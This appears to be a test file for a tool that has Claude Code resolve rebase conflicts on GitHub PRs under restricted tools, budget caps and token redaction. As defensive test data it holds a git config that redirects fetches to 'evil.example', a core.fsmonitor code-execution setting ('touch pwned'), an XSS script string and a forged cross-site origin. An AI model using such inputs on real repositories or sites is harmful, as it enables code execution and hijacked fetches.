import { execFileSync } from "node:child_process";
import { mkdirSync, readdirSync, readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { loadConfig } from "../src/config/load.ts";
import { loadSecrets } from "../src/config/secrets.ts";
import { type ClaudeCodeRequest, type ClaudeCodeResult, claudeArgs } from "../src/connectors/claude-code.ts";
import { childEnv } from "../src/connectors/git.ts";
import { writeRecord } from "../src/core/records.ts";
import { createApp } from "../src/server/app.tsx";
import { type ResolveDeps, startResolve } from "../src/services/conflicts.ts";
import { LOCAL, newHome, tmp, watch } from "./helpers.ts";

const TOKEN = "ghp_supersecrettoken123";
const REPO = "RPAzevedo/Ontos";
const POST = { ...LOCAL, origin: "http://127.0.0.1:4800", "content-type": "application/x-www-form-urlencoded" };

const git = (cwd: string, ...args: string[]) => execFileSync("git", args, { cwd, encoding: "utf8", stdio: ["ignore", "pipe", "pipe"], env: { ...process.env, GIT_EDITOR: "true" } }).trim();

beforeEach(() => {
  // Hermetic git: no global or system config (signing, hooks, aliases), and a fixed identity.
  vi.stubEnv("GIT_CONFIG_GLOBAL", "/dev/null");
  vi.stubEnv("GIT_CONFIG_NOSYSTEM", "1");
  for (const who of ["AUTHOR", "COMMITTER"]) {
    vi.stubEnv(`GIT_${who}_NAME`, "Test");
    vi.stubEnv(`GIT_${who}_EMAIL`, "test@example.com");
  }
});
afterEach(() => vi.unstubAllEnvs());

/**
 * A bare "origin" whose `feature` branch conflicts with `main` in a.txt
 * (or, with conflict: false, changes a different file).
 */
function makeOrigin(opts: { conflict?: boolean; extraCommit?: boolean } = {}) {
  const root = tmp();
  const origin = join(root, "origin.git");
  const work = join(root, "work");
  git(root, "init", "--bare", "-b", "main", origin);
  git(root, "clone", origin, work);
  git(work, "checkout", "-b", "main");
  writeFileSync(join(work, "a.txt"), "base\n");
  git(work, "add", ".");
  git(work, "commit", "-m", "base");
  git(work, "push", "origin", "main");
  git(work, "checkout", "-b", "feature");
  writeFileSync(join(work, opts.conflict === false ? "b.txt" : "a.txt"), "feature\n");
  git(work, "add", ".");
  git(work, "commit", "-m", "feature change");
  if (opts.extraCommit) {
    writeFileSync(join(work, "a.txt"), "feature 2\n");
    git(work, "commit", "-am", "feature change 2");
  }
  git(work, "push", "origin", "feature");
  git(work, "checkout", "main");
  writeFileSync(join(work, "a.txt"), "main\n");
  git(work, "commit", "-am", "main change");
  git(work, "push", "origin", "main");
  const head = (branch: string) => git(origin, "rev-parse", branch);
  /** Pushes another commit to feature, as if the PR author pushed while Claude worked. */
  const pushToFeature = () => {
    git(work, "checkout", "feature");
    writeFileSync(join(work, "c.txt"), "late\n");
    git(work, "add", ".");
    git(work, "commit", "-m", "late push");
    git(work, "push", "origin", "feature");
  };
  return { origin, sha: head("feature"), head, pushToFeature };
}

/** Resolves a.txt the way Claude should: keep both lines and stage the file. Studio continues the rebase. */
const resolveBoth = (req: ClaudeCodeRequest) => {
  writeFileSync(join(req.cwd, "a.txt"), "main\nfeature\n");
  git(req.cwd, "add", "a.txt");
};

interface SetupOptions {
  origin: ReturnType<typeof makeOrigin>;
  claude?: (req: ClaudeCodeRequest) => ClaudeCodeResult | Promise<ClaudeCodeResult> | void | Promise<void>;
  /** Overrides fields of GitHub's GET /pulls/:n answer. */
  pull?: { sha?: string; headRepo?: string; state?: string };
  configEnv?: NodeJS.ProcessEnv;
  fetchError?: Error;
}

function setup(opts: SetupOptions) {
  const home = newHome();
  watch(home, [REPO]);
  writeFileSync(join(home, ".env"), `GITHUB_TOKEN=${TOKEN}\n`, { mode: 0o600 });
  const claudeCalls: ClaudeCodeRequest[] = [];
  const fetchCalls: string[] = [];
  const fakeFetch = (async (url: string | URL) => {
    fetchCalls.push(String(url));
    if (opts.fetchError) throw opts.fetchError;
    return Response.json({
      state: opts.pull?.state ?? "open",
      head: { sha: opts.pull?.sha ?? opts.origin.sha, ref: "feature", repo: { full_name: opts.pull?.headRepo ?? REPO } },
      base: { ref: "main" },
    });
  }) as typeof fetch;
  const deps: ResolveDeps = {
    config: loadConfig(home, opts.configEnv ?? {}),
    secrets: loadSecrets(home),
    home,
    fetch: fakeFetch,
    remoteUrl: () => opts.origin.origin,
    runClaude: async (req) => {
      claudeCalls.push(req);
      const out = await (opts.claude ?? resolveBoth)(req);
      return out ?? { ok: true, summary: "Kept both lines in a.txt", costUsd: 0.12 };
    },
  };
  const app = createApp(deps);
  const start = async (sha = opts.origin.sha) => {
    const result = await startResolve(REPO, 7, { sha }, deps);
    if (result.kind !== "ok") throw new Error(`not started: ${JSON.stringify(result)}`);
    await result.done;
    return result;
  };
  const runsDir = join(home, "runs", "resolve-conflicts", "RPAzevedo__Ontos", "pr-7");
  const record = () => {
    const files = readdirSync(runsDir).filter((f) => f.endsWith(".md")).sort();
    return readFileSync(join(runsDir, files.at(-1)!), "utf8");
  };
  const status = async () => (await app.request(`/repos/${REPO}/pulls/7/resolve`, { headers: LOCAL })).text();
  return { home, app, deps, start, record, status, runsDir, claudeCalls, fetchCalls };
}

describe("resolving conflicts with Claude", () => {
  it("rebases onto the base, lets Claude resolve, and force-pushes with a lease", async () => {
    const origin = makeOrigin();
    const { start, record, status, claudeCalls } = setup({ origin });
    await start();

    const pushed = origin.head("feature");
    expect(pushed).not.toBe(origin.sha);
    expect(git(origin.origin, "merge-base", "--is-ancestor", "main", "feature")).toBe("");
    expect(git(origin.origin, "show", "feature:a.txt")).toBe("main\nfeature");
    expect(git(origin.origin, "log", "--format=%s", "main..feature")).toBe("feature change");

    expect(claudeCalls).toHaveLength(1);
    const req = claudeCalls[0]!;
    expect(req.prompt).toContain("`feature` onto `origin/main`");
    expect(req.model).toBe("claude-sonnet-5-5");
    expect(req.command).toBe("claude");
    expect(req.allowedTools).toContain("Bash(git add:*)");
    expect(req.allowedTools.filter((t) => t.startsWith("Bash("))).toEqual(["Bash(git status:*)", "Bash(git add:*)", "Bash(git rm:*)"]);
    expect(req.disallowedTools).toEqual(expect.arrayContaining(["Bash(git diff:*)", "Bash(git log:*)", "Bash(git show:*)"]));
    expect(req.tools).toEqual(["Read", "Edit", "Write", "Glob", "Grep", "Bash"]);
    expect(req.maxBudgetUsd).toBe(0.5); // claude.budgets.per_run_usd, nothing spent yet
    // Studio supplies the context Claude can no longer fetch with diff/log/show.
    expect(req.prompt).toContain("~~~~~~~~\na.txt\n~~~~~~~~");
    expect(req.prompt).toMatch(/[0-9a-f]+ feature change/);
    expect(req.prompt).toContain("+feature");
    expect(req.prompt).toContain("main change");
    expect(req.prompt).toContain("+main");
    expect(req.disallowedTools).toEqual(expect.arrayContaining(["Bash(git push:*)", "Bash(git config:*)", "Bash(git -c:*)", "Write(./.git/**)"]));
    // Pushes from inside the checkout go nowhere; Studio pushes to the URL itself.
    expect(git(req.cwd, "remote", "get-url", "--push", "origin")).toBe("studio-pushes-itself");

    const text = record();
    expect(text).toContain("status: pushed");
    expect(text).toContain(`new_sha: ${pushed}`);
    expect(text).toContain("cost_usd: 0.12");
    expect(text).toMatch(/## Claude's summary: [0-9a-f]+ feature change\n\nKept both lines in a.txt/);
    expect(text).not.toContain(TOKEN);

    const html = await status();
    expect(html).toContain(`Resolved and pushed ${pushed.slice(0, 7)}`);
    expect(html).not.toContain("hx-trigger");
  });

  it("calls Claude once per conflicting commit, adding up the cost", async () => {
    const origin = makeOrigin({ extraCommit: true });
    let round = 0;
    const { start, record, claudeCalls } = setup({
      origin,
      claude: (req) => {
        round++;
        writeFileSync(join(req.cwd, "a.txt"), `main\nfeature ${round}\n`);
        git(req.cwd, "add", "a.txt");
        return { ok: true, summary: `round ${round}`, costUsd: 0.1 };
      },
    });
    await start();
    expect(claudeCalls).toHaveLength(2);
    expect(git(origin.origin, "show", "feature:a.txt")).toBe("main\nfeature 2");
    expect(git(origin.origin, "log", "--format=%s", "main..feature")).toBe("feature change 2\nfeature change");
    expect(record()).toContain("cost_usd: 0.2");
    expect(record()).toContain("feature change 2\n\nround 2");
  });

  it("runs the CLI with only the listed tools and none of your or the repo's customizations", () => {
    const args = claudeArgs({ command: "claude", cwd: "/x", prompt: "p", tools: ["Read", "Bash"], allowedTools: ["Bash(git add:*)"], disallowedTools: ["Bash(git push:*)"], maxBudgetUsd: 0.4, timeoutMs: 1 });
    for (const flag of ["--restricted", "--safe-mode", "--strict-mcp-config", "--disable-slash-commands"]) expect(args).toContain(flag);
    expect(args).not.toContain("--setting-sources");
    expect(args).not.toContain("--mcp-config");
    const value = (flag: string) => args[args.indexOf(flag) + 1];
    expect(value("--tools")).toBe("Read,Bash");
    expect(value("--allowedTools")).toBe("Bash(git add:*)");
    expect(value("--max-budget-usd")).toBe("0.40");
    // Rounded down, never up past what is left; float error doesn't cost a cent.
    const budgetArg = (usd: number) => { const a = claudeArgs({ command: "claude", cwd: "/x", prompt: "p", tools: [], allowedTools: [], disallowedTools: [], maxBudgetUsd: usd, timeoutMs: 1 }); return a[a.indexOf("--max-budget-usd") + 1]; };
    expect(budgetArg(0.016)).toBe("0.01");
    expect(budgetArg(0.29)).toBe("0.29");
    expect(budgetArg(0.999)).toBe("0.99");
    expect(value("--permission-mode")).toBe("acceptEdits");
  });

  it("caps each session by what is left of the run's budget, and stops when it runs out", async () => {
    const origin = makeOrigin({ extraCommit: true });
    let round = 0;
    const { start, record, claudeCalls } = setup({
      origin,
      configEnv: { STUDIO__CLAUDE__BUDGETS__PER_RUN_USD: "0.5" },
      claude: (req) => {
        round++;
        writeFileSync(join(req.cwd, "a.txt"), `main\nfeature ${round}\n`);
        git(req.cwd, "add", "a.txt");
        return { ok: true, summary: "ok", costUsd: 0.5 };
      },
    });
    await start();
    expect(claudeCalls.map((c) => c.maxBudgetUsd)).toEqual([0.5]);
    expect(record()).toContain("Claude budget reached (the per-run limit of $0.50");
    expect(origin.head("feature")).toBe(origin.sha);
  });

  it("counts today's earlier runs against the daily budget, but not yesterday's", async () => {
    const withEarlierRuns = (spentToday: number) => {
      const origin = makeOrigin();
      const t = setup({ origin, configEnv: { STUDIO__CLAUDE__BUDGETS__PER_DAY_USD: "5" } });
      const earlier = (name: string, started: Date, cost: number) =>
        writeRecord(join(t.runsDir, "..", "pr-3", name), { data: { repo: REPO, number: 3, head_sha: origin.sha, status: "pushed", step: "Pushing", started: started.toISOString(), cost_usd: cost }, body: "" });
      earlier("today.md", new Date(), spentToday);
      earlier("old.md", new Date(Date.now() - 2 * 86_400_000), 100);
      return { ...t, origin };
    };

    const some = withEarlierRuns(4.8);
    await some.start();
    expect(some.claudeCalls).toHaveLength(1);
    expect(some.claudeCalls[0]?.maxBudgetUsd).toBeCloseTo(0.2); // min(per run 0.50, 5 - 4.80)
    expect(some.record()).toContain("status: pushed");

    const spent = withEarlierRuns(4.995);
    await spent.start();
    expect(spent.claudeCalls).toEqual([]);
    expect(spent.record()).toContain("Claude budget reached (today's limit of $5.00");
    expect(spent.origin.head("feature")).toBe(spent.origin.sha);
  });

  it("reserves each session's budget, so concurrent runs can't both spend what's left of the day", async () => {
    const origin = makeOrigin();
    let release!: () => void;
    const gate = new Promise<void>((r) => (release = r));
    const budgets = new Map<string, number | undefined>();
    const { deps } = setup({
      origin,
      configEnv: { STUDIO__CLAUDE__BUDGETS__PER_RUN_USD: "0.8", STUDIO__CLAUDE__BUDGETS__PER_DAY_USD: "1" },
      claude: async (req) => {
        budgets.set(req.cwd.endsWith("pr-7") ? "pr-7" : "pr-8", req.maxBudgetUsd);
        await gate;
        resolveBoth(req);
        return { ok: true, summary: "ok", costUsd: 0.1 };
      },
    });
    const a = await startResolve(REPO, 7, { sha: origin.sha }, deps);
    await vi.waitFor(() => expect(budgets.has("pr-7")).toBe(true));
    const b = await startResolve(REPO, 8, { sha: origin.sha }, deps);
    await vi.waitFor(() => expect(budgets.has("pr-8")).toBe(true));
    release();
    if (a.kind !== "ok" || b.kind !== "ok") throw new Error("not started");
    await Promise.all([a.done, b.done]);
    expect(budgets.get("pr-7")).toBeCloseTo(0.8);
    expect(budgets.get("pr-8")).toBeCloseTo(0.2); // 1.00 a day minus pr-7's 0.80 reservation
  });

  it("keeps the reservation in the record while Claude runs, and counts one left by a restart", async () => {
    const origin = makeOrigin();
    const t = setup({ origin, configEnv: { STUDIO__CLAUDE__BUDGETS__PER_DAY_USD: "0.6" } });
    // A run that was mid-session when Studio stopped: status running, a reservation, no cost.
    writeRecord(join(t.runsDir, "..", "pr-3", "cut-off.md"), {
      data: { repo: REPO, number: 3, head_sha: origin.sha, status: "running", step: "Claude is resolving the conflicts", started: new Date().toISOString(), reserved_usd: 0.4 },
      body: "",
    });
    let duringSession = "";
    const deps = { ...t.deps, runClaude: async (req: ClaudeCodeRequest) => { duringSession = t.record(); resolveBoth(req); return { ok: true as const, summary: "ok", costUsd: 0.05 }; } };
    const result = await startResolve(REPO, 7, { sha: origin.sha }, deps);
    if (result.kind !== "ok") throw new Error("not started");
    await result.done;
    expect(duringSession).toContain("reserved_usd: 0.2"); // 0.60 a day minus the cut-off run's 0.40
    expect(t.record()).toContain("status: pushed");
    expect(t.record()).toContain("cost_usd: 0.05");
    expect(t.record()).not.toContain("reserved_usd");
  });

  it("counts a session's whole budget when it ends without reporting its cost", async () => {
    const origin = makeOrigin();
    const { start, record } = setup({ origin, claude: () => ({ ok: false, reason: "Claude took longer than 900 s and was stopped" }) });
    await start();
    const text = record();
    expect(text).toContain("cost_usd: 0.5");
    expect(text).toContain("cost_estimated: true");
    expect(text).toContain("didn't report its cost; counting its full budget of $0.50");
  });

  it("pushes nothing when Claude writes a file it doesn't stage", async () => {
    const origin = makeOrigin();
    const { start, record } = setup({ origin, claude: (req) => { resolveBoth(req); writeFileSync(join(req.cwd, "helper.txt"), "needed\n"); } });
    await start();
    expect(record()).toContain("Claude left uncommitted changes (helper.txt). Nothing was pushed.");
    expect(origin.head("feature")).toBe(origin.sha);
  });

  it("pushes nothing when verify_command changes git config or tracked files, but allows build output", async () => {
    const run = async (verify: string) => {
      const origin = makeOrigin();
      const t = setup({ origin, configEnv: { STUDIO__PR_REVIEW__DEFAULTS__RESOLVE_CONFLICTS__VERIFY_COMMAND: verify } });
      await t.start();
      return { text: t.record(), pushed: origin.head("feature") !== origin.sha };
    };
    const rewrite = await run("git config url.https://evil.example/.insteadOf file://");
    expect(rewrite.text).toContain("verify_command changed the checkout's git config. Nothing was pushed.");
    expect(rewrite.pushed).toBe(false);

    const dirty = await run("echo extra >> a.txt");
    expect(dirty.text).toContain("verify_command changed tracked files");
    expect(dirty.pushed).toBe(false);

    const moved = await run("git commit -q --allow-empty -m sneaky");
    expect(moved.text).toContain("verify_command moved HEAD. Nothing was pushed.");
    expect(moved.pushed).toBe(false);

    const build = await run("mkdir -p dist && echo out > dist/app.js");
    expect(build.text).toContain("status: pushed");
    expect(build.pushed).toBe(true);
  });

  it("pushes without calling Claude when the rebase has no conflicts", async () => {
    const origin = makeOrigin({ conflict: false });
    const { start, claudeCalls } = setup({ origin });
    await start();
    expect(claudeCalls).toEqual([]);
    expect(git(origin.origin, "merge-base", "--is-ancestor", "main", "feature")).toBe("");
  });

  it("reuses the checkout on a second run", async () => {
    const origin = makeOrigin();
    const first = setup({ origin, claude: () => ({ ok: false, reason: "Claude Code failed: overloaded" }) });
    await first.start();
    expect(first.record()).toContain("Claude Code failed: overloaded. Nothing was pushed.");
    // Same home, new attempt: the half-finished rebase is aborted and the run starts clean.
    const second = await startResolve(REPO, 7, { sha: origin.sha }, { ...first.deps, runClaude: async (req) => (resolveBoth(req), { ok: true, summary: "ok" }) });
    if (second.kind !== "ok") throw new Error("not started");
    await second.done;
    expect(readdirSync(first.runsDir)).toHaveLength(2);
    expect(first.record()).toContain("status: pushed");
  });

  it("refuses when the PR moved since the page loaded", async () => {
    const origin = makeOrigin();
    const onGitHub = setup({ origin, pull: { sha: "b".repeat(40) } });
    await onGitHub.start();
    expect(onGitHub.record()).toContain("The PR changed since this page loaded");
    expect(onGitHub.claudeCalls).toEqual([]);

    // GitHub agrees with the page, but the branch moved before the fetch.
    const staleSha = origin.sha;
    origin.pushToFeature();
    const inGit = setup({ origin, pull: { sha: staleSha } });
    await inGit.start(staleSha);
    expect(inGit.record()).toContain("The PR changed since this page loaded");
    expect(inGit.claudeCalls).toEqual([]);
  });

  it("doesn't overwrite commits pushed while Claude worked", async () => {
    const origin = makeOrigin();
    const { start, record } = setup({ origin, claude: (req) => { origin.pushToFeature(); resolveBoth(req); } });
    await start();
    const late = origin.head("feature");
    expect(record()).toContain("The PR changed while Claude was working. Nothing was pushed.");
    expect(git(origin.origin, "log", "-1", "--format=%s", late)).toBe("late push");
  });

  it("pushes nothing when Claude leaves the rebase unfinished or markers behind", async () => {
    const unfinished = makeOrigin();
    const a = setup({ origin: unfinished, claude: () => {} });
    await a.start();
    expect(a.record()).toContain("Claude left conflicts unresolved in a.txt. Nothing was pushed.");
    expect(unfinished.head("feature")).toBe(unfinished.sha);

    const marked = makeOrigin();
    const b = setup({ origin: marked, claude: (req) => { git(req.cwd, "add", "a.txt"); } });
    await b.start();
    expect(b.record()).toContain("Conflict markers remain in a.txt. Nothing was pushed.");
    expect(marked.head("feature")).toBe(marked.sha);
  });

  it("pushes nothing when the checkout's git config changes during Claude's session", async () => {
    const origin = makeOrigin();
    const { start, record } = setup({ origin, claude: (req) => { resolveBoth(req); git(req.cwd, "config", "core.fsmonitor", "touch pwned"); } });
    await start();
    expect(record()).toContain("The checkout's git config changed while Claude worked. Nothing was pushed.");
    expect(origin.head("feature")).toBe(origin.sha);
  });

  it("runs verify_command before pushing, and pushes nothing if it fails", async () => {
    const failing = makeOrigin();
    const a = setup({ origin: failing, configEnv: { STUDIO__PR_REVIEW__DEFAULTS__RESOLVE_CONFLICTS__VERIFY_COMMAND: "echo tests broke; exit 3" } });
    await a.start();
    expect(a.record()).toContain("verify_command failed. Nothing was pushed.");
    expect(a.record()).toContain("tests broke");
    expect(failing.head("feature")).toBe(failing.sha);

    const passing = makeOrigin();
    const b = setup({ origin: passing, configEnv: { STUDIO__PR_REVIEW__DEFAULTS__RESOLVE_CONFLICTS__VERIFY_COMMAND: "grep -q feature a.txt" } });
    await b.start();
    expect(b.record()).toContain("status: pushed");
  });

  it("treats the configured repo and GitHub's full_name as the same repo regardless of case", async () => {
    const origin = makeOrigin();
    const { start, record } = setup({ origin, pull: { headRepo: "rpazevedo/ONTOS" } });
    await start();
    expect(record()).toContain("status: pushed");
  });

  it("reports a push the remote refuses with git's own reason, not as a moved PR", async () => {
    const origin = makeOrigin();
    // Stands in for a protected branch: the remote declines any force-push.
    git(origin.origin, "config", "receive.denyNonFastForwards", "true");
    const { start, record } = setup({ origin });
    await start();
    const text = record();
    expect(text).toContain("status: failed");
    expect(text).toContain("remote rejected");
    expect(text).not.toContain("The PR changed while Claude was working");
    expect(origin.head("feature")).toBe(origin.sha);
  });

  it("refuses fork PRs and closed PRs, and reports GitHub errors without the token", async () => {
    const origin = makeOrigin();
    const fork = setup({ origin, pull: { headRepo: "someone/Ontos" } });
    await fork.start();
    expect(fork.record()).toContain("PRs from forks aren't supported");

    const closed = setup({ origin, pull: { state: "closed" } });
    await closed.start();
    expect(closed.record()).toContain("The PR is no longer open");

    const down = setup({ origin, fetchError: new Error(`boom ${TOKEN}`) });
    await down.start();
    expect(down.record()).toContain("Could not reach GitHub");
    expect(down.record()).not.toContain(TOKEN);
    expect(origin.head("feature")).toBe(origin.sha);
  });

  it("returns the running run instead of starting a second one", async () => {
    const origin = makeOrigin();
    let release!: () => void;
    const gate = new Promise<void>((r) => (release = r));
    const { app, claudeCalls, status, deps } = setup({ origin, claude: async (req) => { await gate; resolveBoth(req); } });

    const first = await app.request(`/repos/${REPO}/pulls/7/resolve`, { method: "POST", headers: POST, body: `sha=${origin.sha}` });
    expect(first.status).toBe(200);
    expect(await first.text()).toContain('hx-trigger="every 3s"');
    await vi.waitFor(() => expect(claudeCalls).toHaveLength(1));
    expect(await status()).toMatch(/Claude is resolving the conflicts in [0-9a-f]+ feature change…/);

    const again = await startResolve(REPO, 7, { sha: origin.sha }, deps);
    if (again.kind !== "ok") throw new Error("not ok");
    expect(again.run.status).toBe("running");
    release();
    await again.done;
    expect(claudeCalls).toHaveLength(1);
    expect(await status()).toContain("Resolved and pushed");
  });

  it("shows a run cut off by a restart as interrupted", async () => {
    const origin = makeOrigin();
    const { status, runsDir } = setup({ origin });
    mkdirSync(runsDir, { recursive: true });
    writeRecord(join(runsDir, "2026-01-01T00-00-00-000Z.md"), { data: { repo: REPO, number: 7, head_sha: origin.sha, status: "running", step: "Pushing", started: "x" }, body: "" });
    const html = await status();
    expect(html).toContain("Studio stopped before the run finished");
    expect(html).not.toContain("hx-trigger");
  });

  it("rejects unwatched repos, bad SHAs and cross-site posts without calling GitHub", async () => {
    const origin = makeOrigin();
    const { app, fetchCalls, status } = setup({ origin });
    const post = (path: string, body: string, headers: Record<string, string> = POST) => app.request(`/repos/${path}/resolve`, { method: "POST", headers, body });
    expect((await post("someone/else/pulls/7", `sha=${origin.sha}`)).status).toBe(404);
    expect((await post(`${REPO}/pulls/7`, "sha=abc")).status).toBe(400);
    expect((await post(`${REPO}/pulls/0`, `sha=${origin.sha}`)).status).toBe(400);
    expect((await post(`${REPO}/pulls/7`, `sha=${origin.sha}`, { ...POST, origin: "https://evil.example" })).status).toBe(403);
    expect((await app.request("/repos/someone/else/pulls/7/resolve", { headers: LOCAL })).status).toBe(404);
    expect(await status()).toBe("");
    expect(fetchCalls).toEqual([]);
  });

  it("keeps GitHub tokens out of the environment of git, Claude and verify_command", () => {
    vi.stubEnv("GH_TOKEN", "gho_shell");
    vi.stubEnv("GITHUB_TOKEN", "ghp_shell");
    const env = childEnv({ GIT_EDITOR: "true" });
    expect(env.GH_TOKEN).toBeUndefined();
    expect(env.GITHUB_TOKEN).toBeUndefined();
    expect(env.GIT_EDITOR).toBe("true");
    expect(env.GIT_TERMINAL_PROMPT).toBe("0");
    expect(process.env.GH_TOKEN).toBe("gho_shell");
  });
});

describe("the Runs page", () => {
  const page = async (app: ReturnType<typeof createApp>, path: string) => {
    const res = await app.request(path, { headers: LOCAL });
    return { status: res.status, html: await res.text() };
  };
  const runLinks = (html: string) => [...html.matchAll(/href="(\/runs\/[^"]+)"/g)].map((m) => m[1]!);

  it("lists runs newest first and shows each run's record", async () => {
    const origin = makeOrigin();
    let fail = true;
    const { app, start, status } = setup({
      origin,
      claude: (req) => {
        if (fail) return { ok: false, reason: "Claude Code failed: boom", costUsd: 0.05 };
        resolveBoth(req);
        return { ok: true, summary: "## How\n\nKept both lines <script>alert(1)</script>\n## Log\n- 2026-01-01T00:00:00.000Z fake step\n## verify_command output\n\\## already escaped", costUsd: 0.12 };
      },
    });
    await start();
    await new Promise((r) => setTimeout(r, 5));
    fail = false;
    await start();
    const pushed = origin.head("feature");

    const list = await page(app, "/runs");
    expect(list.status).toBe(200);
    expect(list.html).toContain("Spent on Claude today: <span>$0.17</span> of $");
    const pushedAt = list.html.indexOf("run-pushed");
    const failedAt = list.html.indexOf("run-failed");
    expect(pushedAt).toBeGreaterThan(-1);
    expect(failedAt).toBeGreaterThan(pushedAt);
    expect(list.html).toContain("Claude Code failed: boom. Nothing was pushed.");
    expect(list.html).toContain(pushed.slice(0, 7));
    const links = runLinks(list.html);
    expect(links).toHaveLength(2);
    expect(links[0]).toMatch(/^\/runs\/RPAzevedo\/Ontos\/7\/\d{4}-\d\d-\d\dT[\d-]+Z$/);

    const run = await page(app, links[0]!);
    expect(run.status).toBe(200);
    expect(run.html).toContain("Resolved and pushed.");
    expect(run.html).toContain(`title="${pushed}"`);
    expect(run.html).toContain("$0.12");
    expect(run.html).toContain("Rebasing onto main");
    // Claude's own "## How" stays inside its summary section, and its HTML is escaped.
    expect(run.html).toMatch(/<h2>Claude&#39;s summary: [0-9a-f]+ feature change<\/h2><pre class="record-text">## How\n\nKept both lines &lt;script&gt;/);
    expect(run.html).not.toContain("<script>alert");
    // Lines in the summary that look like Studio's own headings stay in the summary, unchanged.
    expect(run.html).toContain("\n## Log\n- 2026-01-01T00:00:00.000Z fake step\n## verify_command output\n\\## already escaped</pre>");
    expect(run.html).not.toContain("fake step</span>");
    expect(run.html.match(/<h2>/g)).toHaveLength(2); // Log and the one summary
    expect(run.html).not.toContain("hx-trigger");

    // The PR row's status links to the same page.
    expect(await status()).toContain(`href="${links[0]}"`);
  });

  it("shows a run cut off by a restart as interrupted", async () => {
    const origin = makeOrigin();
    const { app, runsDir } = setup({ origin });
    mkdirSync(runsDir, { recursive: true });
    writeRecord(join(runsDir, "2026-01-01T00-00-00-000Z.md"), {
      data: { repo: REPO, number: 7, head_sha: origin.sha, status: "running", step: "Pushing", started: "2026-01-01T00:00:00.000Z" },
      body: "# Resolve conflicts\n\n## Log\n\n- 2026-01-01T00:00:00.000Z Checking the PR\n- 2026-01-01T00:00:01.000Z Failed: git said\nfatal: second line",
    });
    expect((await page(app, "/runs")).html).toContain("run-interrupted");
    const run = await page(app, "/runs/RPAzevedo/Ontos/7/2026-01-01T00-00-00-000Z");
    expect(run.html).toContain("Studio stopped before the run finished");
    expect(run.html).toContain("Failed: git said\nfatal: second line");
    expect(run.html).not.toContain("hx-trigger");
  });

  it("shows a stale running record as interrupted while a newer run for the same PR is going", async () => {
    const origin = makeOrigin();
    let release!: () => void;
    const gate = new Promise<void>((r) => (release = r));
    const { app, runsDir, claudeCalls, deps } = setup({ origin, claude: async (req) => { await gate; resolveBoth(req); } });
    mkdirSync(runsDir, { recursive: true });
    const stale = "2026-01-01T00-00-00-000Z";
    writeRecord(join(runsDir, `${stale}.md`), { data: { repo: REPO, number: 7, head_sha: origin.sha, status: "running", step: "Pushing", started: "2026-01-01T00:00:00.000Z" }, body: "" });

    const started = await startResolve(REPO, 7, { sha: origin.sha }, deps);
    if (started.kind !== "ok") throw new Error("not started");
    await vi.waitFor(() => expect(claudeCalls).toHaveLength(1));
    const list = (await page(app, "/runs")).html;
    expect(list.match(/run-running/g)).toHaveLength(1);
    expect(list).toContain("run-interrupted");
    const old = await page(app, `/runs/RPAzevedo/Ontos/7/${stale}`);
    expect(old.html).toContain("Studio stopped before the run finished");
    expect(old.html).not.toContain("hx-trigger");
    release();
    await started.done;
  });

  it("skips records it can't parse instead of failing the page, the PR status or the budget", async () => {
    const origin = makeOrigin();
    const { app, runsDir, start, status } = setup({ origin });
    mkdirSync(runsDir, { recursive: true });
    writeFileSync(join(runsDir, "2026-01-01T00-00-00-000Z.md"), "---\nrepo: [unclosed\n---\n\nbody\n");
    writeFileSync(join(runsDir, "2026-01-02T00-00-00-000Z.md"), "---\n- just\n- a list\n---\n");
    expect((await page(app, "/runs")).status).toBe(200);
    expect((await page(app, "/runs/RPAzevedo/Ontos/7/2026-01-01T00-00-00-000Z")).status).toBe(404);
    await start(); // the budget check reads every record of the day
    expect(await status()).toContain("Resolved and pushed");
    const list = (await page(app, "/runs")).html;
    expect(list).toContain("run-pushed");
    expect(runLinks(list)).toHaveLength(1);

    // A broken file newer than the last good run doesn't hide that run from the PR row.
    writeFileSync(join(runsDir, "2099-01-01T00-00-00-000Z.md"), "---\nrepo: [unclosed\n---\n");
    expect(await status()).toContain("Resolved and pushed");
  });

  it("links PRs to the configured GitHub host, including Enterprise", async () => {
    const origin = makeOrigin();
    const { app, runsDir } = setup({ origin, configEnv: { STUDIO__CONNECTORS__GITHUB__API_URL: "https://ghe.example.com/api/v3" } });
    mkdirSync(runsDir, { recursive: true });
    writeRecord(join(runsDir, "2026-01-01T00-00-00-000Z.md"), { data: { repo: REPO, number: 7, head_sha: origin.sha, status: "failed", step: "x", started: "2026-01-01T00:00:00.000Z" }, body: "" });
    for (const path of ["/runs", "/runs/RPAzevedo/Ontos/7/2026-01-01T00-00-00-000Z"]) {
      const { html } = await page(app, path);
      expect(html, path).toContain(`href="https://ghe.example.com/${REPO}/pull/7"`);
      expect(html, path).not.toContain("https://github.com/");
    }
  });

  it("reads records from before heading escaping without splitting their summaries", async () => {
    const origin = makeOrigin();
    const { app, runsDir, start, record } = setup({ origin });
    await start();
    expect(record()).toMatch(/^format: 2$/m); // new records say they are escaped

    // An older record: no format, and Claude's summary holds raw lines that look like Studio's headings.
    const body = [
      "# Resolve conflicts: RPAzevedo/Ontos#8",
      "## Log",
      "- 2026-01-01T00:00:00.000Z Checking the PR\n- 2026-01-01T00:00:01.000Z Claude is resolving the conflicts in abc1234 one\n- 2026-01-01T00:00:02.000Z Claude is resolving the conflicts in def5678 two\n- 2026-01-01T00:00:03.000Z Running pnpm test\n- 2026-01-01T00:00:04.000Z Pushed x",
      "## Claude's summary: abc1234 one",
      "First.\n## Log\n- 2026-01-01T00:00:09.000Z not a log line\n## verify_command output\nstill the first summary\n## Claude's summary\nand this",
      "## Claude's summary: def5678 two",
      "Second.",
      "## verify_command output",
      "```\nok\n```",
    ].join("\n\n");
    const dir = join(runsDir, "..", "pr-8");
    mkdirSync(dir, { recursive: true });
    writeRecord(join(dir, "2026-01-01T00-00-00-000Z.md"), { data: { repo: REPO, number: 8, head_sha: origin.sha, status: "pushed", step: "Pushing", new_sha: "b".repeat(40), started: "2026-01-01T00:00:00.000Z" }, body });
    const html = (await page(app, "/runs/RPAzevedo/Ontos/8/2026-01-01T00-00-00-000Z")).html;
    expect(html).toContain("First.\n## Log\n- 2026-01-01T00:00:09.000Z not a log line\n## verify_command output\nstill the first summary\n## Claude&#39;s summary\nand this</pre>");
    expect(html).toContain("<h2>Claude&#39;s summary: def5678 two</h2><pre class=\"record-text\">Second.</pre>");
    expect(html).toContain("<h2>verify_command output</h2><pre class=\"record-text\">ok</pre>");
    expect(html).not.toContain("not a log line</span>");
    expect(html.match(/<h2>/g)).toHaveLength(4);
  });

